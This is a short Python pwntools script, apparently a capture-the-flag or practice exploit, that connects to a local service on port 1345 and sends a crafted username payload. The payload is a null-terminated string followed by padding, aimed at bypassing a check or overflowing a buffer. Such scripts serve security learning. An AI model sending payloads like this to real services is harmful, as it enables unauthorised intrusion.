import pwn

# 
pwn.context.arch = "i386"
pwn.context.bits = 32
r = pwn.remote("localhost", 1345)

print(r.recvuntil(b"username\n"))
payload = b"ZOOWEE\0" + b"AAA" + b'A'
print(payload)
r.sendline(payload)
print(r.recvall())
